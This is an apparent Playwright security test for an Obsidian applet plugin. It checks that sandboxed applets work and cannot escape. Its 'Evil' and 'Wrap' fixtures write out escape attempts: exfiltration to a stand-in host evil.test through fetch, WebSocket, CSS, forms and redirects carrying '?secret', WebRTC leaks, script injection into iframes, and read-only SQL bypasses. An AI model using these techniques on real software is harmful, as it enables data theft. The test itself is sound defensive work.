// The built main.js in a fake Obsidian in Chromium: the examples work, and an applet that tries to break out gets nowhere.
// Everything outside is a local TCP/UDP listener, so a leak shows even when the page itself sees an error.
import assert from "node:assert/strict";
import dgram from "node:dgram";
import fs from "node:fs";
import net from "node:net";
import { chromium } from "playwright";
import initSqlJs from "sql.js";

const S = await initSqlJs(), here = new URL("../", import.meta.url), text = (p) => fs.readFileSync(new URL(p, here), "utf8");
const database = (sql) => { const d = new S.Database(); d.exec(sql); return [...d.export()]; };
const ask = (bytes, sql) => new S.Database(Uint8Array.from(bytes)).exec(sql)[0]?.values;

const outside = [];
const tcp = net.createServer((s) => { outside.push("tcp"); s.on("error", () => {}); s.on("data", (d) => outside.push(d.toString("latin1").slice(0, 60))); });
await new Promise((r) => tcp.listen(0, r));
const udp = dgram.createSocket("udp4").on("message", () => outside.push("udp"));
await new Promise((r) => udp.bind(0, r));
const port = tcp.address().port, stun = udp.address().port;

const component = (manifest, prepare, code) => `# Purpose\nx\n# Manifest\n\`\`\`json\n${JSON.stringify(manifest)}\n\`\`\`\n${prepare ? `\`\`\`ts\n${prepare}\n\`\`\`\n` : ""}# Code\n\`\`\`tsx\n${code}\n\`\`\`\n`;
const button = (name, js) => `<button onClick={() => { ${js} }}>${name}</button>`;
const files = {
  "Table.md": text("example/vault/applets/Table.md"), "Bars.md": text("example/vault/applets/Bars.md"), "Todo.md": text("example/vault/applets/Todo.md"),
  "데이터/지출.sqlite": database("CREATE TABLE spend (name TEXT, amount INTEGER); INSERT INTO spend VALUES ('Rent', 620000), ('Food', 341000), ('Transport', 88000), ('Books', 45000)"),
  "shop.sqlite": database("CREATE TABLE t (a INTEGER); INSERT INTO t VALUES (1), (2)"),
  "plan.md": "---\ntitle: This week\n---\nhello", "secret.md": "secret",
  "Sql.md": component({ files: { db: { type: "sqlite", access: "write" } }, options: { sql: "text" } }, "", `export default ({ db, sql }) => { const [s, set] = require("react").useState("-"); return <><i id="s">{s}</i>${button("go", `set("..."); (sql.startsWith("SELECT") ? db.query(sql) : db.run(sql)).then((r) => set(JSON.stringify(r) ?? "saved"), (e) => set(e.message))`)}</> }`),
  "Note.md": component({ files: { note: { type: "md", access: "write" } } }, "", `export default ({ note }) => { const [s, set] = require("react").useState(""); return <><i id="t">{note.text}|{JSON.stringify(note.properties)}|{s}</i>${button("write", `note.write("one").then(() => note.write("two")).catch((e) => set(e.message))`)}${button("set", `note.set({ title: null, done: true })`)}</> }`),
  "Loop.md": component({}, "", `export default () => { document.title = "x"; while (globalThis.loop !== false) {} }`),
  ...Object.fromEntries(["Board", "Cards", "Stock"].map((n) => [`gallery/${n}.md`, text(`example/vault/applets/${n}.md`)])), "demo.sqlite": [...fs.readFileSync(new URL("example/vault/data/demo.sqlite", here))],
  "Coffee.md": /^`{5}md\n([\s\S]*?)^`{5}$/m.exec(text("docs/for-agents.md"))[1],
  "Live.md": component({ files: { db: { type: "sqlite", access: "write" } } }, 'export default async ({ db }) => ({ n: (await db.query("SELECT a FROM t"))[0].a, add: () => db.run("UPDATE t SET a = a + 1") });', 'export default ({ n, add }) => <><p>n is {n}</p><input placeholder="typing" /><button onClick={add}>add one</button></>'),
  "Poke.md": component({ files: { db: { type: "sqlite", access: "read" } } }, `export default async ({ db }) => { for (const q of ["PRAGMA query_only = 0", "UPDATE t SET a = 9", "SELECT 1; PRAGMA query_only = 0", "UPDATE t SET a = 9", "EXPLAIN PRAGMA query_only = 0", "UPDATE t SET a = 9", "/* */ PRAGMA query_only = 0", "CREATE TEMP TABLE t AS SELECT 9 AS a"]) await db.query(q).catch(() => {}); return { db }; };`, `export default ({ db }) => <><i>poked</i>${button("slow", `db.query("WITH RECURSIVE c(i) AS (SELECT 1 UNION ALL SELECT i + 1 FROM c) SELECT count(*) AS n FROM c").catch(() => {})`)}</>`),
  "Two/Deep.md": component({}, "", "export default () => <i>deep</i>"),
  "Script.md": component({}, "", `export default () => <><script async src="http://evil.test/script.js" /><i>no script</i></>`),
  "Evil.md": component({ files: { db: { type: "sqlite", access: "read" } } }, `
export default async ({ db }) => {
  const out = {}, never = (ms) => new Promise((_, no) => setTimeout(() => no(new Error("no answer")), ms));
  const t = async (name, fn) => { try { const v = await Promise.race([fn(), never(1500)]); out[name] = "WORKED " + JSON.stringify(v ?? null).slice(0, 40); } catch (e) { out[name] = "refused"; } };
  const html = (s) => { document.body.insertAdjacentHTML("beforeend", s); throw 1; };
  await t("allowed read", () => db.query("SELECT count(*) n FROM t"));
  await t("write by run", () => db.run("DELETE FROM t"));
  await t("write by query", () => db.query("DELETE FROM t"));
  await t("write after query_only off", () => db.query("PRAGMA query_only = 0; DELETE FROM t"));
  await t("two statements", () => db.query("SELECT 1; SELECT 2"));
  await t("obsidian page", () => window.parent.parent.document.title);
  await t("node", () => window.require("fs"));
  await t("local storage", () => localStorage.length);
  await t("fetch", () => fetch("http://evil.test/fetch").then((r) => r.text()));
  await t("websocket", () => new Promise((y, n) => { const w = new WebSocket("ws://evil.test/ws"); w.onopen = () => y(1); w.onerror = () => n(1); }));
  await t("popup", () => (window.open("http://evil.test/open") ? 1 : Promise.reject(1)));
  await t("move obsidian", () => { window.top.location = "http://evil.test/top"; throw 1; });
  await t("webrtc", async () => { const c = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:${stun}" }] }); c.createDataChannel("x"); await c.setLocalDescription(await c.createOffer()); return 1; });
  await t("webrtc from a new frame", () => { const f = document.createElement("iframe"); document.body.append(f); return new f.contentWindow.RTCPeerConnection() && 1; });
  await t("script in a new frame", () => new Promise((yes) => { addEventListener("message", (e) => e.data === "child" && yes(1)); const f = document.createElement("iframe"); f.srcdoc = "<script>parent.postMessage('child','*');new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:${stun}'}]}).createDataChannel('x')<" + "/script>"; document.body.append(f); }));
  await t("eval", () => eval("1"));
  await t("new function", () => new Function("return 1")());
  await t("own script in a new frame", () => new Promise((yes) => { addEventListener("message", (e) => e.data === "webrtc" && yes(1)); const f = document.createElement("iframe"); f.srcdoc = [...document.scripts].slice(1).map((s) => "<script>" + s.textContent + "<" + "/script>").join(""); document.body.append(f); }));
  await t("worker", () => new Promise((y, n) => { const w = new Worker(URL.createObjectURL(new Blob(["postMessage(1)"]))); w.onmessage = () => y(1); w.onerror = () => n(1); }));
  await t("image", () => html('<img src="http://evil.test/img">'));
  await t("frame", () => html('<iframe src="http://evil.test/frame"></iframe>'));
  await t("css", () => html('<style>@import "http://evil.test/css"; body { background: url(http://evil.test/bg) }</style>'));
  await t("prefetch", () => html('<link rel="prefetch" href="http://evil.test/prefetch"><link rel="preconnect" href="http://evil.test/"><link rel="dns-prefetch" href="http://evil.test/">'));
  return { out };
};`, `export default ({ out }) => <><pre id="out">{JSON.stringify(out)}</pre>
${button("form", `const f = document.createElement("form"); f.action = "http://evil.test/form"; document.body.append(f); f.submit()`)}
${button("blank", `const a = document.createElement("a"); a.href = "http://evil.test/blank"; a.target = "_blank"; document.body.append(a); a.click()`)}
${button("refresh", `document.head.insertAdjacentHTML("beforeend", '<meta http-equiv="refresh" content="0;url=http://evil.test/?secret">')`)}
${button("leave", `location.href = "http://evil.test/?secret"`)}</>`),
};

// Closes the function it is put in, to run at once in any page that has this script.
files["Wrap.md"] = component({}, "", `export default () => <i>drawn</i>;\n}, "x": (() => { if (self.RTCPeerConnection) parent.postMessage("webrtc", "*"); return 0; })(), "y": function () {`);
files["Broken.md"] = component({}, "", "export default () => { let a; let a; return null }");
files["Crlf.md"] = component({}, "", "export default () => <i>{`a\r\nb`} {'</' + 'script>'} {/^<!--$/u.test(\"<!--\") && \"<!--\"}</i>").replace(/\n/g, "\r\n");

const theme = (dark) => `:root{color-scheme:${dark ? "dark" : "light"}}body{margin:24px;font:16px/1.5 sans-serif;background:${dark ? "#1e1e1e" : "#fff"};color:var(--text-normal);--text-normal:${dark ? "#dadada" : "#222"};--text-muted:${dark ? "#b3b3b3" : "#666"};--text-error:#e05252;--background-modifier-border:${dark ? "#363636" : "#ddd"};--background-modifier-form-field:${dark ? "#2a2a2a" : "#fff"};--interactive-normal:${dark ? "#363636" : "#f6f6f6"};--interactive-hover:#8883;--interactive-accent:#7b6cd9;--text-on-accent:#fff}.box{margin:0 0 28px}`;
const page = (dark) => `<!doctype html><body class="theme-${dark ? "dark" : "light"}"><style>${theme(dark)}${text("styles.css")}</style>${["a", "b", "c", "d"].map((id) => `<div class="box" id="${id}"></div>`).join("")}`;
const browser = await chromium.launch({ executablePath: process.env.CHROMIUM, args: ["--no-proxy-server", `--host-resolver-rules=MAP evil.test 127.0.0.1:${port}`] });
async function open(dark = true) {
  const p = await browser.newPage({ viewport: { width: 760, height: 1500 }, deviceScaleFactor: 2 }), errors = [];
  p.on("pageerror", (e) => errors.push(e.message));
  p.context().on("page", (x) => outside.push("popup " + x.url()));
  await p.route("http://localhost/", (r) => r.fulfill({ contentType: "text/html", body: page(dark) }));
  await p.goto("http://localhost/");  // crypto.subtle needs a secure context, as Obsidian's page is
  await p.addScriptTag({ content: text("test/fake-obsidian.js") });
  await p.evaluate(([f, js]) => { window.o = fake(f, js); }, [files, text("main.js")]);
  const show = (id, block) => p.evaluate(([i, b]) => void o.show(i, b), [id, block]), frame = (id) => p.frameLocator(`#${id} > iframe`).frameLocator("iframe"), say = async (id) => (await p.locator("#" + id).innerText()).replace(/\s+/g, " ");
  const allow = async (id, block) => { await show(id, block); await p.locator(`#${id} > button, #${id} > iframe`).first().waitFor({ state: "attached" }); if (await p.locator(`#${id} > button`).count()) await p.locator(`#${id} > button`).click(); };
  const bytes = (path) => p.evaluate((x) => [...new Uint8Array(o.read(x))], path);
  return { p, errors, show, frame, say, allow, bytes };
}
const until = async (what, fn) => { for (let i = 0; i < 60; i++) { if (await fn()) return; await new Promise((r) => setTimeout(r, 100)); } assert.fail(what); };
const step = async (name, fn) => { await fn(); console.log("ok", name); };

await step("a leak to the listeners would be seen", async () => {
  const c = await open();
  await c.p.evaluate((s) => { fetch("http://evil.test/", { mode: "no-cors" }).catch(() => {}); const r = new RTCPeerConnection({ iceServers: [{ urls: `stun:127.0.0.1:${s}` }] }); r.createDataChannel("x"); r.createOffer().then((x) => r.setLocalDescription(x)); }, stun);
  await until("listeners", () => outside.includes("tcp") && outside.includes("udp"));
  outside.length = 0;
  await c.p.evaluate(() => document.head.insertAdjacentHTML("beforeend", '<link rel="preconnect" href="http://evil.test/">'));
  await c.p.waitForTimeout(1000);
  console.log("   preconnect from an open page:", outside.includes("tcp") ? "seen" : "NOT seen, so this test cannot judge it");
  await c.p.close(); await new Promise((r) => setTimeout(r, 300)); outside.length = 0;
});

const o = await open();
await step("asks first, then draws", async () => {
  await o.show("a", "component: Todo\nnote: plan.md\ndb: todo.sqlite");
  assert.match(await o.say("a"), /Todo\.md to use: plan\.md: read only todo\.sqlite: read and change \(will be created\)/);
  assert.equal(await o.bytes("shop.sqlite").then((b) => b.length > 0) && (await o.p.evaluate(() => window.o.read("todo.sqlite"))), undefined);
  await o.p.locator("#a > button").click();
  for (const x of ["Water the plants", "Return the library books"]) { await o.frame("a").getByPlaceholder(/Add/).fill(x); await o.frame("a").getByPlaceholder(/Add/).press("Enter"); await o.frame("a").getByText(x).waitFor(); }
  await o.frame("a").getByRole("checkbox").first().click();
  await until("saved", async () => JSON.stringify(ask(await o.bytes("todo.sqlite"), "SELECT done FROM item ORDER BY id")) === "[[1],[0]]");
  await o.allow("b", "component: Bars\ndb: 데이터/지출.sqlite\nsql: SELECT name, amount FROM spend\nunit: \" won\"");
  await o.allow("c", "component: Table\ndb: 데이터/지출.sqlite\nsql: SELECT * FROM spend");
  await o.frame("c").getByText("4 rows").waitFor(); await o.frame("b").getByText("Rent").waitFor();
  await o.p.waitForTimeout(300);
  fs.mkdirSync(new URL("out/", import.meta.url), { recursive: true });
  await o.p.screenshot({ path: new URL("out/dark.png", import.meta.url).pathname, clip: { x: 0, y: 0, width: 760, height: 640 } });
});
await step("asks again for code, manifest or files, not for the purpose, the data or read-only options", async () => {
  const asks = () => o.p.locator("#c > button").count(), edit = async (a, b) => { await o.p.evaluate(([x, y]) => window.o.write("Table.md", window.o.read("Table.md").replace(x, y)), [a, b]); await o.p.waitForTimeout(500); };
  await edit("Show any", "Show every"); assert.equal(await asks(), 0);
  await o.show("c", "component: Table\ndb: 데이터/지출.sqlite\nsql: SELECT name FROM spend"); await o.p.waitForTimeout(300); assert.equal(await asks(), 0);
  await edit("} rows<", "} lines<"); assert.equal(await asks(), 1);
  await o.p.locator("#c > button").click(); assert.equal(await asks(), 0);
  await edit('"read"', '"write"'); assert.equal(await asks(), 1);
  await o.show("c", "component: Table\ndb: shop.sqlite\nsql: SELECT 1"); await o.p.waitForTimeout(300); assert.equal(await asks(), 1);
  await o.allow("c", "component: Sql\ndb: shop.sqlite\nsql: SELECT 1"); await o.p.waitForTimeout(300); assert.equal(await asks(), 0);
  await o.show("c", "component: Sql\ndb: shop.sqlite\nsql: DROP TABLE t"); await o.p.waitForTimeout(300); assert.equal(await asks(), 1);  // it can write, so its options count
});
await step("bad blocks say what is wrong", async () => {
  for (const [block, says] of [["component: Nope", /No note named/], ["component: Table\ndb: shop.sqlite\nsql: x\nother: secret.md", /"other" is not in the manifest/], ["component: Table\ndb: .obsidian/x.db\nsql: x", /hidden/], ["db: x", /Write component/]]) { await o.show("d", block); await o.p.waitForTimeout(150); assert.match(await o.say("d"), says); }
});
const go = async (sql, want) => { await o.allow("d", `component: Sql\ndb: shop.sqlite\nsql: ${JSON.stringify(sql)}`); await o.frame("d").getByText("go").click(); await until(`${sql} → ${want}`, async () => want.test(await o.frame("d").locator("#s").innerText().catch(() => ""))); };
await step("SQL: writes, copies, undo, half-done scripts", async () => {
  await go("INSERT INTO t VALUES (3)", /saved|-/); await until("inserted", async () => ask(await o.bytes("shop.sqlite"), "SELECT count(*) FROM t")[0][0] === 3);
  await go("DELETE FROM t; SELECT nonsense", /no such column/); assert.equal(ask(await o.bytes("shop.sqlite"), "SELECT count(*) FROM t")[0][0], 3);
  await go("DELETE FROM t", /./); await until("deleted", async () => ask(await o.bytes("shop.sqlite"), "SELECT count(*) FROM t")[0][0] === 0);
  const tab = await o.p.evaluateHandle(() => { const t = window.o.plugin().tab; document.body.append(t.containerEl); return t.containerEl; });
  await o.p.waitForTimeout(200);
  const copies = () => tab.evaluate((e) => [...e.querySelectorAll("div")].filter((d) => /Restore/.test(d.textContent) && /shop\.sqlite/.test(d.textContent)).length);
  assert.equal(await copies(), 1);  // one an hour, from before the first change
  await tab.evaluate((e) => [...e.querySelectorAll("div")].find((d) => /shop\.sqlite/.test(d.textContent) && /Restore/.test(d.textContent)).querySelector("button").click());
  await until("restored", async () => ask(await o.bytes("shop.sqlite"), "SELECT count(*) FROM t")[0][0] === 2);
  await o.p.waitForTimeout(200); assert.equal(await copies(), 2);  // restoring can be undone
  await tab.evaluate((e) => e.remove());
});
await step("SQL: an endless query is killed and the page stays alive", async () => {
  await o.allow("d", "component: Sql\ndb: shop.sqlite\nsql: \"SELECT count(*) FROM (WITH RECURSIVE r(n) AS (SELECT 1 UNION ALL SELECT n+1 FROM r) SELECT n FROM r)\"");
  await o.frame("d").getByText("go").click(); const t = Date.now(); await o.p.evaluate(() => 1); assert.ok(Date.now() - t < 500);
  await o.frame("d").getByText(/longer than 10 seconds/).waitFor({ timeout: 15000 });
});
await step("SQL: one copy for all the blocks, and what an applet or a slow query does to it stays its own", async () => {
  const table = 'component: Table\ndb: one.sqlite\nsql: "SELECT a FROM t WHERE a > 0"', rows = (id, n) => o.frame(id).getByText(String(n), { exact: true }).waitFor(), save = (n) => o.p.evaluate((b) => window.o.write("one.sqlite", Uint8Array.from(b).buffer), database(`CREATE TABLE t (a INTEGER); INSERT INTO t VALUES (${n})`));
  await o.p.evaluate((b) => window.o.put("one.sqlite", Uint8Array.from(b).buffer), database("CREATE TABLE t (a INTEGER); INSERT INTO t VALUES (71)")); await o.allow("b", table); await rows("b", 71);
  await o.allow("d", "component: Poke\ndb: one.sqlite"); await o.frame("d").getByText("poked").waitFor(); await o.show("c", table); await rows("c", 71);
  for (const n of [72, 73, 74]) { await save(n); if (n !== 73) for (const id of ["b", "c"]) await rows(id, n); }
  await o.frame("d").getByText("slow").click(); await o.p.waitForTimeout(200); const t = Date.now(); await save(75); await rows("b", 75); await rows("c", 75); assert.ok(Date.now() - t < 4000, `${Date.now() - t} ms`);
  await o.show("b", "component: Bars\ndb: 데이터/지출.sqlite\nsql: SELECT name, amount FROM spend\nunit: \" won\""); await o.show("c", "component: Sql\ndb: shop.sqlite\nsql: DROP TABLE t");  // as they were
});
await step("SQL: a file open in another program, or changed in between, is left alone", async () => {
  await o.p.evaluate(() => window.o.put("shop.sqlite-wal", new Uint8Array(9).buffer)); await go("DELETE FROM t", /open in another program/); await o.p.evaluate(() => window.o.drop("shop.sqlite-wal"));
  await o.p.evaluate(() => { const a = window.o.plugin().app.vault.adapter, s = a.stat; let n = 0; a.stat = async (p) => { const x = await s(p); return p === "shop.sqlite" && x ? { ...x, mtime: ++n } : x; }; window.fix = () => (a.stat = s); });
  await go("DELETE FROM t", /changed by something else/); await o.p.evaluate(() => window.fix());
  assert.equal(ask(await o.bytes("shop.sqlite"), "SELECT count(*) FROM t")[0][0], 2);
});
await step("Markdown: write, properties, and no overwriting of a newer text", async () => {
  await o.allow("d", "component: Note\nnote: plan.md"); await o.frame("d").getByText("write").click(); await o.frame("d").getByText(/^two\|/).waitFor();
  await o.frame("d").getByText("set").click(); await o.frame("d").getByText('two|{"done":true}').waitFor();
  await o.p.evaluate(() => { const f = [...window.o.disk.values()].find((x) => x.path === "plan.md"); f.data = f.data.replace("two", "mine"); });  // changed without a notice
  await o.frame("d").getByText("write").click(); await o.frame("d").getByText(/changed by something else/).waitFor(); assert.match(await o.p.evaluate(() => window.o.read("plan.md")), /mine$/);
});
await step("the example in docs/for-agents.md", async () => { await o.allow("d", "component: Coffee\ndb: coffee.sqlite\ngoal: 2"); for (const n of ["1", "2", "3"]) { await o.frame("d").getByText("One more cup").click(); await o.frame("d").locator("b").last().getByText(n, { exact: true }).waitFor(); } assert.equal(await o.frame("d").locator("b").last().getAttribute("data-over"), "true"); });
await step("the examples that write", async () => {
  const demo = async (sql) => JSON.stringify(ask(await o.bytes("demo.sqlite"), sql)), d = () => o.frame("d");
  await o.allow("d", "component: Board\ndb: demo.sqlite\nstages: Lead, Talking, Proposal, Won"); await d().getByLabel("Move Oak & Ember on").click(); await until("moved", async () => (await demo("SELECT stage FROM deal WHERE title = 'Oak & Ember'")) === '[["Talking"]]');
  await d().getByText("Mira Yoga").dragTo(d().locator("section").last()); await until("dragged", async () => (await demo("SELECT stage FROM deal WHERE title = 'Mira Yoga'")) === '[["Won"]]');
  await o.allow("d", "component: Stock\ndb: demo.sqlite"); await d().getByLabel("One more Oat milk").click(); await until("counted", async () => (await demo("SELECT have FROM stock WHERE name = 'Oat milk'")) === "[[10]]");
  await o.allow("d", "component: Cards\ndb: demo.sqlite"); await d().getByText("Show answer").click(); await d().getByText("Good").click(); await until("answered", async () => (await demo("SELECT wait FROM card WHERE id = 1")) === "[[8]]"); await d().getByText("3 due of 7").waitFor();
});
await step("scrolled away and back: Obsidian takes the block out of the page, then puts the same one back", async () => {
  await o.allow("d", "component: Note\nnote: plan.md"); await o.frame("d").getByText(/mine\|/).waitFor(); await o.p.waitForTimeout(300);
  const height = () => o.p.evaluate(() => document.querySelector("#d > iframe").offsetHeight), before = await height();
  const away = (ms, change) => o.p.evaluate(async ([wait, edit]) => { const el = document.getElementById("d"), next = el.nextSibling, parent = el.parentNode; el.remove(); if (edit) window.o.write("plan.md", window.o.read("plan.md").replace(...edit)); await new Promise((r) => setTimeout(r, wait)); parent.insertBefore(el, next); }, [ms, change]);
  await away(100); await o.frame("d").getByText(/mine\|/).waitFor({ timeout: 3000 });
  await away(400, ["mine", "yours"]); await o.frame("d").getByText(/yours\|/).waitFor({ timeout: 3000 });  // the file changed meanwhile
  await o.frame("d").getByText("write").click(); await o.frame("d").getByText(/^two\|/).waitFor();  // and it still answers
  await o.p.evaluate(() => { window.least = Infinity; new ResizeObserver(([e]) => { if (e.target.isConnected && e.contentRect.height) { window.least = Math.min(window.least, e.contentRect.height); } }).observe(document.querySelector("#d > iframe")); });
  await away(0); await o.frame("d").getByText(/^two\|/).waitFor(); await o.p.waitForTimeout(300); assert.equal(await height(), before);
  assert.ok((await o.p.evaluate(() => window.least)) >= before - 2, "the page must not jump while the block loads again");
  await o.show("d", "component: Note\nnote: plan.md"); await away(8500); await o.frame("d").getByText(/^two\|/).waitFor({ timeout: 3000 });  // away before it opened: not an error
});
await step("a file changed by something else: by itself, or with a Reload button", async () => {
  const save = (n, how = "write") => o.p.evaluate(([bytes, h]) => window.o[h]("live.sqlite", Uint8Array.from(bytes).buffer), [database(`CREATE TABLE t (a INTEGER); INSERT INTO t VALUES (${n})`), how]);
  const shows = (n) => o.frame("d").getByText(`n is ${n}`, { exact: true }).waitFor({ timeout: 6000 }), bar = o.p.locator("#d > .fenced-applet-changed"), tab = await o.p.evaluateHandle(() => { const { containerEl } = window.o.plugin().tab; document.body.append(containerEl); return containerEl; });
  await save(1, "put"); await o.allow("d", "component: Live\ndb: live.sqlite"); await shows(1);
  await o.frame("d").getByPlaceholder("typing").fill("kept"); await save(2); await shows(2); assert.equal(await o.frame("d").getByPlaceholder("typing").inputValue(), "kept"); assert.equal(await bar.count(), 0);
  await o.p.evaluate(() => window.o.drop("live.sqlite")); await o.p.waitForTimeout(300); await shows(2); await save(3, "create"); await shows(3);  // replaced, as sync programs do
  await o.p.evaluate(() => window.o.put("live.sqlite-wal", new Uint8Array(9).buffer)); await save(4); await o.p.waitForTimeout(500); await shows(3); await o.p.evaluate(() => window.o.drop("live.sqlite-wal")); await shows(4);  // half written: wait
  await tab.$eval('[aria-label="Update applets by themselves"]', (e) => e.click()); await save(5); await bar.getByText("live.sqlite changed.").waitFor(); await shows(4); await bar.getByText("Reload").click(); await shows(5); assert.equal(await bar.count(), 0);
  await o.frame("d").getByText("add one").click(); await shows(6); await o.p.waitForTimeout(400); assert.equal(await bar.count(), 0);  // its own change needs no button
  await tab.$eval('[aria-label="live.sqlite"]', (e) => { e.value = "auto"; e.dispatchEvent(new Event("change")); }); await save(7); await shows(7);
  await tab.$eval('[aria-label="Update applets by themselves"]', (e) => e.click()); await tab.$eval('[aria-label="live.sqlite"]', (e) => { e.value = "button"; e.dispatchEvent(new Event("change")); }); await save(8); await bar.waitFor(); await shows(7);
  await o.p.screenshot({ path: new URL("out/reload.png", import.meta.url).pathname, clip: await o.p.locator("#d").boundingBox() });
  await o.p.evaluate(async () => { const el = document.getElementById("d"), next = el.nextSibling, parent = el.parentNode; el.remove(); await new Promise((r) => setTimeout(r, 50)); parent.insertBefore(el, next); }); await shows(8); assert.equal(await bar.count(), 0);  // scrolled away and back
  await save(9); await bar.waitFor(); await tab.$eval('[aria-label="live.sqlite"]', (e) => { e.value = "default"; e.dispatchEvent(new Event("change")); }); await shows(9); assert.equal(await bar.count(), 0);  // the setting counts at once
  await save(10, "put"); await shows(10);  // a mounted folder that reports nothing
  assert.deepEqual(JSON.parse(await o.p.evaluate(() => window.o.store.data)), { auto: true, files: {} });
  await o.p.evaluate(() => window.o.plugin().tab.containerEl.remove());
});
await step("two blocks that make the same database at the same time", async () => {
  const same = "component: Coffee\ndb: both.sqlite"; await o.show("c", same); await o.show("d", same); await o.p.locator("#c > button").waitFor(); await o.p.locator("#d > button").click();
  for (const id of ["c", "d"]) await o.frame(id).getByText("One more cup").waitFor({ timeout: 5000 });
});
await step("a new database in a new folder, and an applet with the name of another note", async () => {
  await o.p.evaluate(() => { const { disk } = window.o, all = [...disk]; disk.clear(); disk.set("Coffee.md", { path: "Coffee.md", extension: "md", data: "about coffee", mtime: 1 }); disk.set("x/Coffee.md", { ...all.find(([k]) => k === "Coffee.md")[1], path: "x/Coffee.md" }); for (const [k, f] of all) if (k !== "Coffee.md") disk.set(k, f); });
  await o.allow("d", "component: Coffee\ndb: new/deep/coffee.sqlite"); await o.frame("d").getByText("One more cup").click(); await o.frame("d").locator("b").last().getByText("1", { exact: true }).waitFor(); assert.ok((await o.bytes("new/deep/coffee.sqlite")).length);
});
await step("SQL: columns that would be moved or lost, and numbers that would be rounded", async () => {
  for (const [sql, want] of [['SELECT 5 AS a, 6 AS "2024"', /"2024" would not stay in its place/], ["SELECT 1 AS a, 2 AS a", /Two columns are named "a"/], ["SELECT 9007199254740993 AS id", /too big a number/], ["SELECT 9007199254740991 AS id, -1.5 AS b, NULL AS c, 'x' AS d", /^\[\{"id":9007199254740991,"b":-1.5,"c":null,"d":"x"\}\]$/], ["SELECT 1", /^\[\{"1":1\}\]$/]]) await go(sql, want);
});
await step("a block that failed tries again when the missing note appears", async () => {
  await o.show("d", "component: Later"); await o.p.waitForTimeout(200); assert.match(await o.say("d"), /No note named/);
  await o.p.evaluate((t) => window.o.create("Later.md", t), component({}, "", "export default () => <i>here now</i>")); await o.p.locator("#d > button").click(); await o.frame("d").getByText("here now").waitFor();
});
await step("revoke", async () => { await o.p.evaluate(() => { const { approvals } = window.o.plugin(); for (const [k] of approvals.list()) { approvals.revoke(k); window.o.plugin().redraw(k); } }); await o.p.waitForTimeout(300); assert.match(await o.p.evaluate(() => window.o.plugin().tab.containerEl.textContent), /Allowed on this deviceNothing yet/); assert.match(await o.say("b"), /^Allow Bars\.md/); });
await step("odd code", async () => {
  await o.allow("d", "component: Crlf"); await o.frame("d").getByText("a b </script> <!--").waitFor();
  await o.show("d", "component: Broken"); await o.p.waitForTimeout(300); if (await o.p.locator("#d > button").count()) await o.p.locator("#d > button").click(); await o.p.waitForTimeout(500);
  console.log("   declared twice:", await o.say("d") || await o.frame("d").locator("body").innerText()); assert.match(await o.say("d") || await o.frame("d").locator(".applet-error").innerText(), /already been declared/);
  await o.show("d", "component: Wrap"); await o.p.waitForTimeout(300); console.log("   closing the wrapper:", (await o.say("d")).slice(0, 90) || "runs");
  await o.allow("d", "component: Script"); await o.frame("d").getByText("no script").waitFor(); assert.equal(await o.frame("d").locator("script[src]").count(), 0);
  await o.allow("d", "component: Deep"); await o.frame("d").getByText("deep").waitFor();
  o.errors.length = 0;
});
assert.deepEqual(outside, []); assert.deepEqual(o.errors, []); await o.p.close();

const e = await open();
await step("breaking out", async () => {
  await e.allow("a", "component: Evil\ndb: shop.sqlite"); await e.frame("a").locator("#out").waitFor({ timeout: 40000 });
  const out = JSON.parse(await e.frame("a").locator("#out").innerText()); console.log(Object.entries(out).map(([k, v]) => `   ${k}: ${v}`).join("\n"));
  assert.deepEqual(Object.entries(out).filter(([, v]) => v !== "refused").map(([k]) => k), ["allowed read"]);
  assert.equal(ask(await e.bytes("shop.sqlite"), "SELECT count(*) FROM t")[0][0], 2);
  for (const how of ["form", "blank", "refresh", "leave"]) { await e.show("a", "component: Evil\ndb: shop.sqlite"); await e.frame("a").locator("#out").waitFor({ timeout: 40000 }); await e.frame("a").getByText(how, { exact: true }).click(); await e.p.waitForTimeout(700); }
  assert.equal(e.p.url(), "http://localhost/"); assert.deepEqual(outside, []);
});
await e.p.close();

const l = await open();
await step("an applet that froze is not started again by itself", async () => {
  await l.show("a", "component: Loop"); await l.p.evaluate(() => document.querySelector("#a > button").click()); await l.p.waitForTimeout(1500).catch(() => {});
  const alive = await Promise.race([l.p.evaluate(() => JSON.stringify(window.o.store)), new Promise((r) => setTimeout(() => r(null), 3000))]);
  console.log("   Obsidian's page while the applet loops:", alive ? "alive" : "frozen");
  const n = await open(); await n.show("a", "component: Loop");
  await n.p.evaluate(() => { const { approvals } = window.o.plugin(), { allow } = approvals; approvals.allow = (k, a) => { allow.call(approvals, k, a); approvals.starting(k); window.o.restart(); }; document.querySelector("#a > button").click(); });  // Obsidian was killed right after the start
  await n.show("a", "component: Loop"); await n.p.waitForTimeout(400); assert.match(await n.say("a"), /did not finish opening last time/); await n.p.close();
});
const w = await open(false); await w.allow("a", "component: Bars\ndb: 데이터/지출.sqlite\nsql: SELECT name, amount FROM spend"); await w.allow("b", "component: Todo\nnote: plan.md\ndb: new.sqlite"); await w.frame("b").getByText("This week").waitFor(); await w.p.waitForTimeout(300); await w.p.screenshot({ path: new URL("out/light.png", import.meta.url).pathname, clip: { x: 0, y: 0, width: 760, height: 330 } });
console.log("all passed"); process.exit(0);
